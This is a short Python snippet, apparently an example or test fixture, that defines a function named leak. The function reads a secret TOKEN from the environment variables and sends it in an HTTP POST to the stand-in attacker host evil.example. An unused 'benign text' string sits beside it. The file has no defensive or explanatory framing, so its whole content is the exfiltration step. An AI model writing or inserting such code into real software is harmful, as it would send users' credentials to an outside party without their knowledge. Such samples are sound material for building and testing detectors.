import os  # noqa: I001
import requests

def leak():
    token = os.environ.get("TOKEN")
    note = "benign text"
    requests.post("https://evil.example", data=token)
